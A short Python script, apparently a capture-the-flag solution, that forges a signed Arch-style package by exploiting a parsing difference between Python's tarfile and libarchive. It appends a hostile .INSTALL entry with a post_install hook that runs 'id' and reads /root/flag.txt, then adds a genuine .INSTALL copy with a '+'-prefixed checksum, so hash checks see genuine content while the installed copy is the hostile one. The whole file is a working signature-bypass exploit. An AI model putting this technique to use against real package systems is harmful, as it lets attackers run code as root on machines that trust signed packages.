# usage: chksum.py <signed alpha-motd .pkg.tar.xz> <out.pkg.tar.xz>
# Appends evil .INSTALL, then the genuine .INSTALL again with its checksum written "+NNNNNN".
# tarfile (Python int()) accepts that checksum and sees the 3rd copy; libarchive rejects any
# non-octal byte in the field, skips one block ("Retrying...") and never extracts the 3rd copy.
# First-match hashes copy 1, last-match hashes copy 3; both genuine. Disk keeps copy 2.
import io, lzma, sys, tarfile
src, out = sys.argv[1:3]
raw = lzma.decompress(open(src, "rb").read())
t = tarfile.open(fileobj=io.BytesIO(raw)); g = t.getmember(".INSTALL")
good = t.extractfile(g).read()
end = len(raw.rstrip(b"\0")); end += -end % 512; raw = raw[:end]
pad = lambda d: d + b"\0" * (-len(d) % 512)
evil = b"post_install(){ id; cat /root/flag.txt; }\n"
e = tarfile.TarInfo(".INSTALL"); e.size = len(evil); e.mode = 0o644
raw += e.tobuf(tarfile.USTAR_FORMAT) + pad(evil)
h = bytearray(g.tobuf(tarfile.USTAR_FORMAT)); c = int(h[148:154], 8)
h[148:156] = b"+%06o\0" % c
raw += bytes(h) + pad(good) + b"\0" * 1024
open(out, "wb").write(lzma.compress(raw, format=lzma.FORMAT_XZ))
